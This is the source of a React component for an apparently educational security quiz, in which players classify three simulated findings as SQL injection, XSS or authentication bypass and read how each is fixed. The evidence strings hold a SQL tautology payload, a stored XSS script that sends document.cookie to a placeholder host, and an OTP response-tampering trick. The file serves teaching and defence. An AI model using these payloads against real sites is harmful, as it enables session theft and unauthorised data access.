// Mission 02 — identify the vulnerability class behind each simulated finding.
import { useState } from "react";
import { sfx } from "../audio";
import { Choice, Feedback, type MissionProps } from "./shared";

const OPTIONS = ["SQL Injection", "Cross-Site Scripting (XSS)", "Authentication bypass"] as const;
const FINDINGS = [
  {
    title: "Finding A — product lookup",
    evidence: "GET /products?id=1' OR '1'='1\n→ 200 OK · response lists every row in the products table",
    answer: 0,
    why: "The quote breaks out of the query string and OR '1'='1 makes the condition always true. Input is being concatenated into SQL; parameterised queries prevent it.",
  },
  {
    title: "Finding B — comment form",
    evidence: "POST /comments  body: <script>new Image().src='//x/?c='+document.cookie</script>\n→ stored · runs in every visitor's browser that opens the page",
    answer: 1,
    why: "User input is stored and rendered as HTML, so the script runs in other users' sessions. Output encoding and a content security policy stop it.",
  },
  {
    title: "Finding C — one-time password check",
    evidence: 'POST /verify-otp  {"otp":"000000"}\n← {"verified":false}   (response edited in a proxy to true)\n→ app proceeds to the account dashboard',
    answer: 2,
    why: "The app trusts a value the client can change instead of enforcing the check on the server. Verification must be decided, and the session issued, server-side.",
  },
] as const;

export function SecureMission({ onComplete }: MissionProps) {
  const [i, setI] = useState(0);
  const [wrong, setWrong] = useState<number[]>([]);
  const [solved, setSolved] = useState(false);
  const [mistakes, setMistakes] = useState(0);
  const f = FINDINGS[i];
  if (!f) return null;

  const choose = (o: number) => {
    if (solved) return;
    if (o === f.answer) {
      setSolved(true);
      sfx("arrive");
    } else {
      setWrong((w) => [...w, o]);
      setMistakes((m) => m + 1);
      sfx("error");
    }
  };
  const next = () => {
    if (i + 1 >= FINDINGS.length) return onComplete(mistakes);
    setI(i + 1);
    setWrong([]);
    setSolved(false);
  };

  return (
    <div className="space-y-4">
      <div className="flex items-center justify-between">
        <h3 className="text-base font-bold">{f.title}</h3>
        <p className="label-mono text-muted-foreground">{i + 1}/{FINDINGS.length} · simulated</p>
      </div>
      <pre className="overflow-x-auto whitespace-pre-wrap border border-rule bg-background/70 p-3 font-mono text-xs leading-relaxed">{f.evidence}</pre>
      <p className="text-sm text-muted-foreground">Which class of vulnerability is this?</p>
      <div className="grid gap-2 sm:grid-cols-3">
        {OPTIONS.map((o, idx) => (
          <Choice key={o} onClick={() => choose(idx)} disabled={solved || wrong.includes(idx)}
            state={solved && idx === f.answer ? "right" : wrong.includes(idx) ? "wrong" : undefined}>
            {o}
          </Choice>
        ))}
      </div>
      {solved && <Feedback tone="ok">{f.why}</Feedback>}
      {!solved && wrong.length > 0 && <Feedback tone="bad">Not that one — look at what the attacker changed and what the server did with it.</Feedback>}
      {solved && (
        <button type="button" autoFocus onClick={next} className="bg-primary px-4 py-2.5 text-sm font-bold uppercase tracking-wider text-primary-foreground">
          {i + 1 >= FINDINGS.length ? "File the report" : "Next finding"}
        </button>
      )}
    </div>
  );
}
